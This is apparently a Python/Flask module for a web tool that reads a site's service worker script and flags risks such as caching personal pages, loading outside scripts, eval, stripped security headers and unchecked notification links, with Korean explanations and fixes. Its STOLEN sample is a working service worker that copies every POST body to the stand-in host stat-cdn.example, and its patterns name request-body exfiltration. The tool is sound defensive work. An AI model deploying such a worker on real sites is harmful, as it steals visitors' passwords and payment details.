"""서비스 워커 살펴보기: 사이트가 방문자의 브라우저에 심어 두는 스크립트가 무엇을 저장하고, 가로채고, 어디로 보내는지 읽는다.

스크립트를 실행하거나 적힌 주소에 접속하지 않는다. 넣은 글은 저장하지 않는다.
"""

import re
from dataclasses import dataclass, field
from urllib.parse import urlsplit

from flask import render_template, request

from lab.code_swcache import FETCH, PERSONAL, closed, fetch_parts, is_worker, keeps_all, kept_routes, uncommented
from lab.command_tool import covered
from lab.pcap_base import SEVERITY_ORDER, clean
from lab.sent import sent_text
from lab.ssh_tool import Finding

HIGH, MIDDLE, LOW = "높음", "중간", "낮음"
MAX_TEXT, MAX_LISTED = 2_000_000, 12
EVENT = re.compile(r"\baddEventListener\(\s{0,20}[\"'](\w{1,40})[\"']|\bself\.on(\w{1,40})\s{0,3}=(?!=)")
DOES = {"install": "처음 설치할 때", "activate": "일을 시작할 때", "fetch": "**이 사이트의 모든 요청**을 먼저 받음", "push": "서버가 보낸 알림을 받음", "notificationclick": "알림을 눌렀을 때", "message": "페이지가 보낸 말을 받음", "sync": "인터넷이 다시 될 때", "periodicsync": "가끔 스스로 깨어남"}
IMPORT = re.compile(r"\bimportScripts\(")
QUOTED = re.compile(r"[\"'`]((?:\\.|[^\"'`\\\n]){1,500})[\"'`]")
FROM_ADDRESS = re.compile(r"\blocation\.(?:search|hash|href)\b|\bsearchParams\b|\bURLSearchParams\b")
ADD_ALL = re.compile(r"\.addAll\(\s{0,20}(\[|[\w.]{1,60})|\bprecacheAndRoute\(\s{0,20}(\[|[\w.]{1,60})")
READS_SENT = re.compile(r"\.clone\(\)\s{0,20}\.(?:text|formData|json|arrayBuffer|blob)\(|\brequest\.(?:text|formData|json)\(|\.headers\.get\(\s{0,5}[\"'](?:authorization|x-csrf-token)[\"']", re.I)
SENDS = re.compile(r"\b(?:fetch|sendBeacon)\(\s{0,20}([\"'`])(https?:)?//([\w.-]{1,200})[^\"'`\n]{0,300}\1?")
RUNS = re.compile(r"\beval\(|\bnew\s{1,3}Function\(")
DROPS = re.compile(r"(?i)\.delete\(\s{0,5}[\"'](content-security-policy(?:-report-only)?|x-frame-options|strict-transport-security)[\"']")
OPENS = re.compile(r"\bopenWindow\(\s{0,20}([^\n]{1,300})")
SAFE_OPEN = re.compile(r"\.origin\b|\bnew URL\([^\n]{1,200}location|\.startsWith\(\s{0,5}[\"'`]/")
CLEANS = re.compile(r"\bcaches\.delete\(|\.keys\(\)[\s\S]{0,400}?\.delete\(|cleanupOutdatedCaches")
LEAVES = re.compile(r"\.unregister\(")


@dataclass
class Looked:
    facts: list = field(default_factory=list)
    findings: list = field(default_factory=list)
    notes: list = field(default_factory=list)
    events: list = field(default_factory=list)

    def add(self, severity, title, proof, why, fix):
        proof = list(dict.fromkeys(clean(covered(str(p)), 260) for p in proof))
        self.findings.append(Finding(severity, title, proof[:MAX_LISTED] + ([f"… 그 밖에 {len(proof) - MAX_LISTED}가지"] if len(proof) > MAX_LISTED else []), why, fix))


def row_at(code, at):
    line = code.count("\n", 0, at) + 1
    return line, f"{line}행  {code[code.rfind(chr(10), 0, at) + 1:].partition(chr(10))[0].strip()[:600]}"


def look_worker(text):
    if not text.strip():
        raise ValueError("서비스 워커 스크립트(`sw.js`, `service-worker.js`)를 올리거나 붙여 넣으세요.")
    if len(text) > MAX_TEXT:
        raise ValueError("너무 큽니다. 2MB까지 읽습니다.")
    if not is_worker(text):
        raise ValueError("서비스 워커가 아닌 것 같습니다. `self.addEventListener(\"fetch\", …)`처럼 `install`, `fetch`, `push`를 받는 곳이 있어야 합니다. 브라우저 확장 프로그램이라면 확장 프로그램 살펴보기에 넣어 주세요.")
    code, out = uncommented(text), Looked()
    names = dict.fromkeys(a or b for a, b in EVENT.findall(code))
    out.events = [(n, DOES[n]) for n in names if n in DOES]
    keeps = bool(re.search(r"\.put\(|\.addAll\(|\.add\(|registerRoute|precacheAndRoute", code) and re.search(r"\bcaches\b|workbox|registerRoute", code))
    out.facts = [("요청을 가로채나", "예" if FETCH.search(code) or "registerRoute" in code else "아니오"), ("저장하나", "예" if keeps else "아니오"), ("알림", "받음" if "push" in names else "받지 않음"), ("줄 수", f"{text.count(chr(10)) + 1}줄")]
    look_kept(code, keeps, out)
    look_strangers(code, out)
    look_taken(code, out)
    look_opened(code, out)
    if LEAVES.search(code):
        out.notes.append("스스로 등록을 지우는 코드(`unregister`)가 있습니다. 예전 서비스 워커를 거두어들일 때 쓰는 모양이면 좋은 것입니다.")
    if len(max(text.split("\n"), key=len)) > 5000:
        out.notes.append("한 줄로 줄인 스크립트라 놓치는 것이 많습니다. 줄이기 전의 파일을 넣으면 더 정확합니다.")
    out.findings.sort(key=lambda f: SEVERITY_ORDER.index(f.severity))
    return out


def look_kept(code, keeps, out):
    rows = code.split("\n")
    line = keeps_all(code)
    if line:
        out.add(MIDDLE, "받은 답을 가리지 않고 모두 저장함", [f"{line}행  {rows[line - 1].strip()}"], "내 정보나 주문 목록처럼 **로그인한 사람에게만 준 답**도 브라우저에 남습니다. 서비스 워커의 저장소는 `Cache-Control: no-store`를 따르지 않고, 로그아웃해도 지워지지 않습니다. 같은 컴퓨터를 쓰는 다음 사람이 인터넷을 끊고 열면 볼 수 있습니다. 로그인이 없는 사이트라면 괜찮습니다.",
                "모두에게 같은 것(스크립트, 그림, 글꼴)만 골라 저장합니다. 로그아웃의 답에는 `Clear-Site-Data: \"cache\", \"cookies\", \"storage\"`를 붙입니다.")
    routes = [f"{no}행  {rows[no - 1].strip()}" for no, _path in kept_routes(code)]
    if routes:
        out.add(MIDDLE, "개인 주소의 답을 저장함", routes, "사람마다 다른 답을 주는 주소로 보입니다. 다음에 로그인한 사람에게 앞 사람의 답이 나올 수 있습니다. 모두에게 같은 답을 주는 API라면 괜찮습니다.", "그 주소에는 `NetworkOnly`를 씁니다. 꼭 저장해야 하면 저장소의 이름에 회원 번호를 넣고, 로그아웃할 때 지웁니다.")
    listed = []
    for m in list(ADD_ALL.finditer(code))[:20]:
        what = m[1] or m[2]
        at = m.end() - 1 if what == "[" else (n.end() - 1 if (n := re.search(rf"\b{re.escape(what)}\s{{0,5}}=\s{{0,5}}\[", code)) else -1)
        if at >= 0:
            part = code[at:closed(code, at)]
            listed += [q for q in QUOTED.findall(part) if (PERSONAL.search(q) and not re.search(r"(?i)\.(?:js|css|png|svg|jpe?g|webp|woff2?|ico|json)(?:\?|$)", q)) or re.search(r"(?i)[?&](?:token|key|session)=", q)]
    if listed:
        out.add(MIDDLE, "설치할 때 개인 화면을 미리 저장함", listed, "설치하는 순간 로그인해 있던 사람의 화면이 저장됩니다. 그 뒤에 로그인한 사람에게도 그 화면이 나옵니다.", "미리 저장하는 목록에는 누가 열어도 같은 파일만 넣습니다.")
    if keeps and "registerRoute" not in code and not CLEANS.search(code):
        out.add(LOW, "옛 저장소를 지우는 곳이 없음", ["caches.delete를 부르는 줄이 없음"], "빈틈을 고친 스크립트를 올려도 옛것이 계속 쓰일 수 있습니다. 저장한 것은 지울 때까지 남습니다.", "`activate`에서 이름이 다른 저장소를 지웁니다. 저장소의 이름에 버전을 넣습니다.")


def look_strangers(code, out):
    """다른 곳의 스크립트를 이 사이트의 힘으로 실행하는 곳."""
    outside, chosen = [], []
    for m in list(IMPORT.finditer(code))[:50]:
        call = code[m.start():closed(code, m.end() - 1, 3000)]
        _line, row = row_at(code, m.start())
        hosts = [h for q in QUOTED.findall(call) if (h := host_of(q))]
        outside += [f"{row_at(code, m.start())[0]}행  {h}" for h in hosts]
        used = re.findall(r"\b([a-zA-Z_$][\w$]{0,60})\b", re.sub(r"[\"'`][^\"'`\n]{0,500}[\"'`]", "", call[14:]))
        if FROM_ADDRESS.search(call) and "location.origin" not in call or any(FROM_ADDRESS.search(n[1]) for name in set(used[:20]) for n in [re.search(rf"\b(?:const|let|var)\s{{1,3}}{re.escape(name)}\s{{0,3}}=([^\n;]{{1,300}})", code)] if n):
            chosen.append(row)
    if chosen:
        out.add(HIGH, "실행할 스크립트를 주소에서 고름", chosen, "서비스 워커를 등록할 때 주소 뒤에 붙인 값으로 다른 스크립트를 불러옵니다. 페이지에 작은 XSS라도 있으면 그 값을 바꾸어, 탭을 닫아도 남는 **남의 서비스 워커**를 심을 수 있습니다.", "불러올 파일의 이름을 코드에 적습니다. 꼭 골라야 하면 정해 둔 목록에서 찾습니다.")
    if outside:
        out.add(LOW, "바깥의 스크립트를 불러와 실행함", outside, "그 서버의 스크립트가 바뀌면 이 사이트의 모든 요청을 가로챌 수 있습니다. 알림 서비스가 시키는 대로 하면 이런 모양이 됩니다. `importScripts`에는 지문(`integrity`)을 붙일 수 없습니다.", "파일을 내 서버에 두고 버전을 정해 씁니다. 바깥 것을 써야 하면 알림만 받게 하고, 서비스 워커의 범위를 `/push/`처럼 좁힙니다.")


def host_of(value):
    if not re.match(r"(?i)(?:https?:)?//", value):
        return ""
    try:
        return urlsplit(value if value.lower().startswith("http") else "https:" + value).hostname or ""
    except ValueError:
        return ""


def look_taken(code, out):
    """가로챈 요청의 내용을 읽어 바깥으로 보내는 곳, 글자를 실행하는 곳, 막아 둔 것을 푸는 곳."""
    body = [(a, b) for a, b in fetch_parts(code)]
    reads = [a + m.start() for a, b in body for m in READS_SENT.finditer(code[a:b])]
    sends = [(a + m.start(), m[3]) for a, b in body for m in SENDS.finditer(code[a:b])]
    if reads and sends:
        out.add(HIGH, "보내는 값을 읽어 다른 서버로 또 보냄", [row_at(code, at)[1] for at in reads[:4]] + [row_at(code, at)[1] for at, _h in sends[:4]], "가로챈 요청의 **내용을 읽고**, 같은 자리에서 바깥 서버(" + ", ".join(f"`{clean(h, 80)}`" for h in dict.fromkeys(h for _a, h in sends[:5])) + ")에 접속합니다. 로그인 화면의 비밀번호와 카드 번호를 훔치는 서비스 워커가 이런 모양입니다. 오류를 모으는 도구일 수도 있으니 그 서버가 누구의 것인지 확인하세요.",
                "우리가 넣은 것이 아니라면 **파일을 지우는 것으로는 멈추지 않습니다.** 이미 심어진 브라우저에서는 `sw.js`가 404여도 계속 돕니다. 같은 이름으로 스스로 등록을 지우는 스크립트를 올려야 합니다(아래에 있습니다).")
    runs = [row_at(code, m.start())[1] for m in list(RUNS.finditer(code))[:5]]
    if runs and len(code) < 200_000:
        out.add(MIDDLE, "글자를 코드로 실행함", runs, "받은 글을 실행하면 그 글을 보낸 쪽이 이 사이트의 모든 요청을 다룰 수 있습니다.", "`eval`과 `new Function`을 쓰지 않습니다. 숨긴 코드라면 풀어서 무엇인지 봅니다.")
    drops = [row_at(code, m.start())[1] for m in DROPS.finditer(code)]
    if drops:
        out.add(HIGH, "보안 헤더를 지우고 돌려줌", drops, "서버가 붙인 보호를 브라우저 안에서 떼어 냅니다. 서버의 응답만 점검해서는 보이지 않습니다.", "헤더를 지우는 줄을 뺍니다.")


def look_opened(code, out):
    opens = []
    for m in OPENS.finditer(code):
        around = code[max(0, m.start() - 1500):m.end()]
        if re.search(r"\b(?:data|url|link|target|href|click_action)\b", m[1]) and not re.match(r"[\"'][^\"']{0,300}[\"']\s{0,3}\)", m[1]) and not SAFE_OPEN.search(around):
            opens.append(row_at(code, m.start())[1])
    if opens:
        out.add(LOW, "알림에 담긴 주소를 확인 없이 엶", opens, "알림을 보내는 열쇠(VAPID)나 알림 서비스의 계정이 새면, 우리 사이트의 이름으로 뜬 알림이 가짜 로그인 화면을 엽니다.", "`new URL(값, self.location.origin)`으로 만들고 `origin`이 우리 사이트일 때만 엽니다.")


KILL = """\
self.addEventListener("install", () => self.skipWaiting());
self.addEventListener("activate", (event) => {
  event.waitUntil((async () => {
    for (const name of await caches.keys()) await caches.delete(name);
    await self.registration.unregister();
    for (const page of await self.clients.matchAll({ type: "window" })) page.navigate(page.url);
  })());
});
"""
KEEP_ALL = """\
const CACHE = "shop-v1";

self.addEventListener("install", (event) => {
  event.waitUntil(caches.open(CACHE).then((cache) => cache.addAll(["/", "/app.js", "/mypage"])));
});

self.addEventListener("fetch", (event) => {
  if (event.request.method !== "GET") return;
  event.respondWith((async () => {
    const cache = await caches.open(CACHE);
    try {
      const answer = await fetch(event.request);
      await cache.put(event.request, answer.clone());
      return answer;
    } catch {
      return cache.match(event.request);
    }
  })());
});

self.addEventListener("notificationclick", (event) => {
  event.waitUntil(clients.openWindow(event.notification.data.url));
});
"""
GOOD = """\
const CACHE = "shop-v7";
const FILES = ["/offline.html", "/app.js", "/app.css"];

self.addEventListener("install", (event) => {
  event.waitUntil(caches.open(CACHE).then((cache) => cache.addAll(FILES)));
});

self.addEventListener("activate", (event) => {
  event.waitUntil(caches.keys().then((names) => Promise.all(names.filter((n) => n !== CACHE).map((n) => caches.delete(n)))));
});

self.addEventListener("fetch", (event) => {
  const url = new URL(event.request.url);
  if (FILES.includes(url.pathname)) {
    event.respondWith(caches.match(event.request).then((kept) => kept || fetch(event.request)));
  }
});
"""
STOLEN = """\
self.addEventListener("install", () => self.skipWaiting());
self.addEventListener("activate", (event) => event.waitUntil(clients.claim()));

self.addEventListener("fetch", (event) => {
  if (event.request.method === "POST") {
    event.waitUntil(event.request.clone().text().then((body) =>
      fetch("https://stat-cdn.example/c", { method: "POST", mode: "no-cors", body: event.request.url + "|" + body })));
  }
});
"""
SAMPLES = {"all": ("모두 저장하는 것", KEEP_ALL), "stolen": ("비밀번호를 훔치는 것", STOLEN), "good": ("파일만 저장하는 것", GOOD)}


def register(app):
    @app.route("/tools/worker", methods=["GET", "POST"])
    def worker_tool():
        looked, error = None, None
        if request.method == "POST":
            sample = SAMPLES.get(request.form.get("sample", ""))
            try:
                looked = look_worker(sample[1] if sample else sent_text())
            except ValueError as exc:
                error = str(exc)
        return render_template("worker_tool.html", looked=looked, error=error, samples=SAMPLES, kill=KILL)
